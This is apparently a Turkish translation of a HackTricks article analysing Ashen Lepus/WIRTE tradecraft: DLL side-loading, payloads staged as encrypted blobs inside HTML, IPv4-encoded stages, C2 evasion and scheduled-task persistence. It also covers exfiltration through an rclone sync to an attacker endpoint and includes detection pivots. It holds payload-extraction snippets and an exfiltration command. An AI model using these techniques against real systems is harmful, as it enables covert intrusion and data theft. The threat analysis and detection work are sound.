# <span class="translation-source-anchor" id="advanced-dll-side-loading-with-html-embedded-payload-staging"></span>HTML içine gömülü yük hazırlama ile gelişmiş DLL yan yüklemesi

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tradecraft-overview"></span>Taktiklere Genel Bakış

Ashen Lepus (diğer adıyla WIRTE), DLL yan yüklemesini, aşamalı HTML yüklerini ve modüler .NET arka kapılarını birleştirerek Orta Doğu’daki diplomatik ağlarda kalıcılık sağlayan, tekrarlanabilir bir yöntem kullandı. Bu teknik, şu unsurlara dayandığından her operatör tarafından yeniden kullanılabilir:<sup>[[1]](#references)</sup>

- **Arşiv tabanlı sosyal mühendislik**: Zararsız PDF’ler, hedeflere bir dosya paylaşım sitesinden RAR arşivi indirmelerini söyler. Arşivde gerçek görünümlü bir belge görüntüleyici EXE’si, güvenilir bir kitaplığın adını taşıyan kötü amaçlı bir DLL (örn. `netutils.dll`, `srvcli.dll`, `dwampi.dll`, `wtsapi32.dll`) ve yem olarak kullanılan bir `Document.pdf` bulunur.
- **DLL arama sırası istismarı**: Kurban EXE’ye çift tıklar, Windows DLL içe aktarmasını geçerli dizinden çözümler ve kötü amaçlı yükleyici (AshenLoader) güvenilir sürecin içinde çalışır; bu sırada şüphe uyandırmamak için yem PDF açılır.
- **Sistemdeki araçlardan yararlanarak aşamalı yükleme**: Sonraki her aşama (AshenStager → AshenOrchestrator → modüller), gerek duyulana kadar diske yazılmaz; zararsız görünen HTML yanıtlarının içine gizlenmiş şifreli blob’lar olarak iletilir.

## <span class="translation-source-anchor" id="multi-stage-side-loading-chain"></span>Çok Aşamalı Yan Yükleme Zinciri

1. **Yem EXE → AshenLoader**: EXE, AshenLoader’ı yan yükler. AshenLoader, ana makine keşfi yapar, verileri AES-CTR ile şifreler ve `token=`, `id=`, `q=` veya `auth=` gibi dönüşümlü parametreler içinde API görünümündeki yollara (örn. `/api/v2/account`) POST isteğiyle gönderir.<sup>[[1]](#references)</sup>
2. **HTML’den çıkarma**: C2, sonraki aşamayı yalnızca istemci IP’si coğrafi olarak hedef bölgeye eşlendiğinde ve `User-Agent` implantla eşleştiğinde açığa çıkararak korumalı alanları boşa düşürür. Denetimler geçildiğinde HTTP gövdesi, Base64/AES-CTR ile şifrelenmiş AshenStager yükünü içeren bir `<headerp>...</headerp>` blob’u barındırır.
3. **İkinci yan yükleme**: AshenStager, `wtsapi32.dll` içe aktaran başka bir meşru ikiliyle birlikte dağıtılır. İkiliye enjekte edilen kötü amaçlı kopya, daha fazla HTML alır ve bu kez AshenOrchestrator’ı elde etmek için `<article>...</article>` içeriğini ayıklar.
4. **AshenOrchestrator**: Base64 kodlu bir JSON yapılandırmasını çözen modüler bir .NET denetleyicisi. Yapılandırmadaki `tg` ve `au` alanları birleştirilerek/özetlenerek AES anahtarına dönüştürülür; bu anahtar `xrk` verisini çözer. Ortaya çıkan baytlar, sonrasında alınan her modül blob’u için XOR anahtarı olarak kullanılır.
5. **Modül iletimi**: Her modül, ayrıştırıcıyı rastgele bir etikete yönlendiren HTML yorumları aracılığıyla tanımlanır; böylece yalnızca `<headerp>` veya `<article>` arayan statik kurallar etkisiz kalır. Modüller arasında kalıcılık (`PR*`), kaldırıcılar (`UN*`), keşif (`SN`), ekran yakalama (`SCT`) ve dosya inceleme (`FE`) bulunur.

### <span class="translation-source-anchor" id="html-container-parsing-pattern"></span>HTML Kapsayıcı Ayrıştırma Kalıbı

```csharp
var tag = Regex.Match(html, "<!--\s*TAG:\s*<(.*?)>\s*-->").Groups[1].Value;
var base64 = Regex.Match(html, $"<{tag}>(.*?)</{tag}>", RegexOptions.Singleline).Groups[1].Value;
var aesBytes = AesCtrDecrypt(Convert.FromBase64String(base64), key, nonce);
var module = XorBytes(aesBytes, xorKey);
LoadModule(JsonDocument.Parse(Encoding.UTF8.GetString(module)));
```

Savunmacılar belirli bir öğeyi engellese veya kaldırsalar bile, operatörün iletimi sürdürmek için HTML yorumunda belirtilen etiketi değiştirmesi yeterlidir.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="quick-extraction-helper-python"></span>Hızlı Çıkarma Yardımcısı (Python)

```python
import base64, re, requests

html = requests.get(url, headers={"User-Agent": ua}).text
tag = re.search(r"<!--\s*TAG:\s*<(.*?)>\s*-->", html, re.I).group(1)
b64 = re.search(fr"<{tag}>(.*?)</{tag}>", html, re.S | re.I).group(1)
blob = base64.b64decode(b64)
# decrypt blob with AES-CTR, then XOR if required
```

## <span class="translation-source-anchor" id="html-staging-evasion-parallels"></span>HTML Aşamalı Yükleme Kaçınma Yöntemlerindeki Benzerlikler

HTML kaçakçılığı üzerine yakın tarihli bir araştırma (Talos), HTML eklerindeki `<script>` bloklarının içinde Base64 dizeleri olarak gizlenen ve çalışma zamanında JavaScript ile çözülen yükleri öne çıkarıyor.<sup>[[2]](#references)</sup> Aynı numara C2 yanıtlarında da yeniden kullanılabilir: şifreli blob’ları bir script etiketinin (veya başka bir DOM öğesinin) içine yerleştirip AES/XOR öncesinde bellekte çözerek sayfanın sıradan HTML gibi görünmesini sağlayın. Talos ayrıca, script etiketleri içindeki katmanlı gizleme yöntemlerini (tanımlayıcıları yeniden adlandırma ve Base64/Caesar/AES kullanımı) gösteriyor; bu yöntemler HTML içinde aşamalı olarak iletilen C2 blob’larına kolayca uyarlanabilir.<sup>[[2]](#references)</sup> Talos’un daha sonraki **gizli metne tuz ekleme** yazısı da burada konuyla ilgili: Base64’ü alakasız HTML yorumlarıyla veya boşluklarla bölmek, tarayıcı tarafında yeniden oluşturmayı çocuk oyuncağı olarak bırakırken basit regex ayıklayıcılarını etkisiz kılmaya yeter.<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="recent-variant-notes-2024-2025"></span>Güncel Varyant Notları (2024-2025)

- Check Point, 2024’te WIRTE kampanyalarının hâlâ arşiv tabanlı yan yüklemeye dayandığını, ancak ilk aşama olarak `propsys.dll` (stagerx64) kullandığını gözlemledi. Stager, sonraki yükü Base64 + XOR ile çözer (anahtar `53`), sabit kodlanmış bir `User-Agent` ile HTTP istekleri gönderir ve HTML etiketleri arasına gömülü şifreli blob’ları ayıklar. Bir dalda aşama, `RtlIpv4StringToAddressA` aracılığıyla çözümlenen uzun bir gömülü IP dizeleri listesinden yeniden oluşturuldu ve ardından yük baytlarına birleştirildi.<sup>[[3]](#references)</sup>
- OWN-CERT, daha önce WIRTE araçlarında yan yüklenen `wtsapi32.dll` bırakıcı DLL’sinin dizeleri Base64 + TEA ile koruduğunu ve şifre çözme anahtarı olarak DLL’nin adını kullandığını; ardından konağı tanımlayan verileri C2’ye göndermeden önce XOR/Base64 ile gizlediğini belgelemişti.<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="reconstructing-ip-encoded-stages"></span>IP ile Kodlanmış Aşamaların Yeniden Oluşturulması

WIRTE’nin 2024 tarihli `propsys.dll` dalı, sonraki PE’nin tek ve kesintisiz bir HTML bloğu içinde bulunmasının gerekmediğini gösteriyor. Yükleyici, aşama baytlarını noktalı dörtlü biçimindeki dizeler olarak saklayıp `RtlIpv4StringToAddressA` ile yeniden oluşturabilir; bu, Hive’ın **IPfuscation** taktikleriyle yakından ilişkili bir yöntemdir.<sup>[[3]](#references)[[5]](#references)</sup> Operasyonel açıdan bu, saldırgan HTML sayfasının bariz bir Base64 yükü yerine zararsız IOC’ler veya yapılandırma verileri gibi görünen içerikler barındırmasını istediğinde kullanışlıdır.

```python
import pathlib, re, socket

text = pathlib.Path("stage.txt").read_text(encoding="utf-8")
ips = re.findall(r'((?:\d{1,3}\.){3}\d{1,3})', text)
blob = b"".join(socket.inet_aton(ip) for ip in ips)
pathlib.Path("stage.bin").write_bytes(blob)
```

Kurtarılan baytlar `MZ` ile başlıyorsa, muhtemelen sonraki PE’yi doğrudan yeniden oluşturmuşsunuzdur. Başlamıyorsa, başta bir XOR/Base64 katmanı ya da adreslerin arasındaki küçük ayırıcı parçalar olup olmadığını kontrol edin.

## <span class="translation-source-anchor" id="swappable-dll-names--host-rotation"></span>Değiştirilebilir DLL Adları ve Ana Bilgisayar Rotasyonu

Bu yöntemin önemli bir özelliği, **HTML/AES/XOR hazırlama arka ucunun aynı kalırken yalnızca yan yükleme çiftinin değişebilmesidir**. WIRTE, kampanyalar boyunca `netutils.dll`, `srvcli.dll`, `dwampi.dll`, `wtsapi32.dll` ve `propsys.dll` arasında geçiş yaptı. Bu kullanışlıdır, çünkü:<sup>[[1]](#references)[[3]](#references)</sup>

- `propsys.dll` ve `wtsapi32.dll`, savunmacıların `%System32%` / `%SysWOW64%` içinde bulunmasını beklediği, dikkat çekmeyen Windows DLL adlarıdır.
- **HijackLibs** gibi herkese açık kataloglar, kopyalanmış bir uygulama dizinindeki bu DLL adlarını yükleyecek birçok ikili dosyayı zaten listeliyor. Böylece operatörler, aşama yükleyicisini yeniden tasarlamadan farklı ana bilgisayarlar kullanabiliyor.
- Her ana bilgisayar için yalnızca dışa aktarılan işlevlerin uyarlanması gerekir. HTML ayrıştırıcısı, AES/XOR rutinleri ve modül yükleyicisi genellikle bir yönlendirme proxy DLL’sine değiştirilmeden aktarılabilir.

Saldırı amaçlı laboratuvar çalışmaları açısından bu, sorunu iki parçaya ayırabileceğiniz anlamına gelir: **(1) seçtiğiniz DLL adını yerel olarak çözen, imzalı ve kararlı bir ana bilgisayar bulmak** ve **(2) aynı aşamalı HTML yükleyici mantığını bu DLL’nin arkasında yeniden kullanmak**.

## <span class="translation-source-anchor" id="crypto--c2-hardening"></span>Kripto ve C2 Güçlendirmesi

- **Her yerde AES-CTR**: Güncel yükleyiciler, 256 bit anahtarları ve nonce’ları (ör. `{9a 20 51 98 ...}`) gömüyor; isteğe bağlı olarak şifre çözme öncesinde/sonrasında `msasn1.dll` gibi dizeleri kullanarak bir XOR katmanı da ekliyor.<sup>[[1]](#references)</sup>
- **Anahtar malzemesi çeşitleri**: Önceki yükleyiciler gömülü dizeleri korumak için Base64 + TEA kullanıyordu; şifre çözme anahtarı ise kötü amaçlı DLL’nin adından (ör. `wtsapi32.dll`) türetiliyordu.<sup>[[4]](#references)</sup>
- **Altyapının bölünmesi ve alt alan adı kamuflajı**: Hazırlama sunucuları araçlara göre ayrılıyor, farklı ASN’lerde barındırılıyor ve bazen meşru görünen alt alan adlarının arkasına yerleştiriliyor. Böylece tek bir aşamanın ortaya çıkarılması diğerlerini açığa çıkarmıyor.
- **Keşif verilerinin gizlice aktarılması**: Sayımla elde edilen veriler artık yüksek değerli uygulamaları saptamak için Program Files listelemelerini de içeriyor ve ana bilgisayardan çıkmadan önce her zaman şifreleniyor.
- **URI değişimi**: Sorgu parametreleri ve REST yolları kampanyalar arasında değişiyor (`/api/v1/account?token=` → `/api/v2/account?auth=`); böylece kırılgan tespitler geçersiz kılınıyor.
- **User-Agent sabitleme ve güvenli yönlendirmeler**: C2 altyapısı yalnızca tam olarak eşleşen UA dizelerine yanıt veriyor; diğer durumlarda ortama uyum sağlamak için zararsız haber veya sağlık sitelerine yönlendiriyor.
- **Koşullu dağıtım**: Sunucular coğrafi olarak sınırlandırılıyor ve yalnızca gerçek implantlara yanıt veriyor. Onaylanmamış istemcilere şüphe uyandırmayan HTML gönderiliyor.

## <span class="translation-source-anchor" id="persistence--execution-loop"></span>Kalıcılık ve Yürütme Döngüsü

AshenStager, Windows bakım görevlerini taklit eden ve örneğin şu şekilde `svchost.exe` aracılığıyla çalışan zamanlanmış görevler oluşturur:<sup>[[1]](#references)</sup>

- `C:\Windows\System32\Tasks\Windows\WindowsDefenderUpdate\Windows Defender Updater`
- `C:\Windows\System32\Tasks\Windows\WindowsServicesUpdate\Windows Services Updater`
- `C:\Windows\System32\Tasks\Automatic Windows Update`

Bu görevler, önyükleme sırasında veya belirli aralıklarla yan yükleme zincirini yeniden başlatarak AshenOrchestrator'ın diske tekrar dokunmadan yeni modüller isteyebilmesini sağlar.

## <span class="translation-source-anchor" id="using-benign-sync-clients-for-exfiltration"></span>Veri Sızdırmak İçin Zararsız Eşitleme İstemcilerinden Yararlanma

Operatörler, özel bir modül aracılığıyla diplomatik belgeleri `C:\Users\Public` dizinine (herkesin okuyabildiği ve şüphe uyandırmayan bir konum) yerleştiriyor, ardından bu dizini saldırganın depolama alanıyla eşitlemek için meşru [Rclone](https://rclone.org/) ikili dosyasını indiriyor. Unit42, bu aktörün veri sızdırmak için Rclone kullandığının ilk kez gözlemlendiğini belirtiyor. Bu durum, normal trafiğe karışmak için meşru eşitleme araçlarından yararlanma yönündeki genel eğilimle örtüşüyor:<sup>[[1]](#references)</sup>

1. **Hazırlama**: hedef dosyaları `C:\Users\Public\{campaign}\` dizinine kopyalayın/toplayın.
2. **Yapılandırma**: saldırganın kontrolündeki bir HTTPS uç noktasını (ör. `api.technology-system[.]com`) gösteren bir Rclone yapılandırması gönderin.
3. **Eşitleme**: trafiğin normal bulut yedeklemelerine benzemesi için `rclone sync "C:\Users\Public\campaign" remote:ingest --transfers 4 --bwlimit 4M --quiet` komutunu çalıştırın.

Rclone meşru yedekleme iş akışlarında yaygın olarak kullanıldığından, savunmacılar olağandışı çalıştırmalara (yeni ikili dosyalar, şüpheli uzak hedefler veya `C:\Users\Public` dizininin aniden eşitlenmesi) odaklanmalıdır.

## <span class="translation-source-anchor" id="detection-pivots"></span>Tespit İçin İpuçları

- Özellikle DLL adları `netutils`, `srvcli`, `dwampi`, `wtsapi32` veya `propsys` ile örtüşüyorsa, beklenmedik biçimde kullanıcıların yazabildiği yollardan DLL yükleyen **imzalı işlemler** için uyarı oluşturun (Procmon filtreleri + `Get-ProcessMitigation -Module`).<sup>[[6]](#references)</sup>
- Şüpheli HTTPS yanıtlarını, **alışılmadık etiketlerin içine gömülmüş veya `<!-- TAG: <xyz> -->` yorumlarıyla gizlenmiş büyük Base64 blokları** açısından inceleyin.
- Önce HTML'yi normalleştirin: Base64 çıkarma işleminden önce **yorumları kaldırıp boşlukları daraltın**; çünkü gizli metne tuz ekleme tarzı kaçınma yöntemleri yükleri yorum sınırlarının ötesine bölebilir.
- HTML avcılığını, JavaScript aracılığıyla AES/XOR işleminden önce çözülen **`<script>` bloklarındaki Base64 dizelerine** (HTML kaçakçılığı tarzı hazırlama) genişletin.
- Özellikle çevresindeki dizeler gerçek ağ hedefleri yerine uzun IPv4 listeleriyken, arka arkaya gelen **`RtlIpv4StringToAddressA` çağrılarını ve ardından yapılan arabellek birleştirme işlemlerini** araştırın.
- Hizmet dışı bağımsız değişkenlerle `svchost.exe` çalıştıran veya bırakıcı dizinlerine yönlendiren **zamanlanmış görevleri** araştırın.
- Yalnızca tam `User-Agent` dizeleri için yük döndüren, diğer durumlarda ise meşru haber/sağlık alan adlarına yönlendiren **C2 yönlendirmelerini** takip edin.
- BT tarafından yönetilen konumların dışında görünen **Rclone** ikili dosyalarını, yeni `rclone.conf` dosyalarını veya `C:\Users\Public` gibi hazırlama dizinlerinden dosya çeken eşitleme işlerini izleyin.

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Hamas'la Bağlantılı Ashen Lepus, Yeni AshTag Kötü Amaçlı Yazılım Paketini Kullanarak Orta Doğu'daki Diplomatik Kurumları Hedef Alıyor](https://unit42.paloaltonetworks.com/hamas-affiliate-ashen-lepus-uses-new-malware-suite-ashtag/)
- [2] [Etiketlerin arasına gizlenmiş: HTML kaçakçılığındaki kaçınma tekniklerine dair bilgiler](https://blog.talosintelligence.com/hidden-between-the-tags-insights-into-evasion-techniques-in-html-smuggling/)
- [3] [Hamas'la bağlantılı tehdit aktörü WIRTE, Orta Doğu'daki operasyonlarını sürdürüyor ve yıkıcı faaliyetlere yöneliyor](https://research.checkpoint.com/2024/hamas-affiliated-threat-actor-expands-to-disruptive-activity/)
- [4] [WIRTE: Kaybolan Zamanın Peşinde](https://www.own.security/en/ressources/blog/wirte-analyse-campagne-cyber-own-cert)
- [5] [Hive fidye yazılımı, tespitten kaçınmak için yeni bir IP gizleme tekniği kullanıyor](https://www.sentinelone.com/blog/hive-ransomware-deploys-novel-ipfuscation-technique/)
- [6] [Sistem dışı konumlardan olası sistem DLL'si yan yüklemesi](https://detection.fyi/sigmahq/sigma/windows/image_load/image_load_side_load_from_non_system_location/)
- [7] [E-posta tehditlerini gizli metne tuz ekleyerek çeşnilendirme](https://blog.talosintelligence.com/seasoning-email-threats-with-hidden-text-salting/)

{{#include ../../../banners/hacktricks-training.md}}
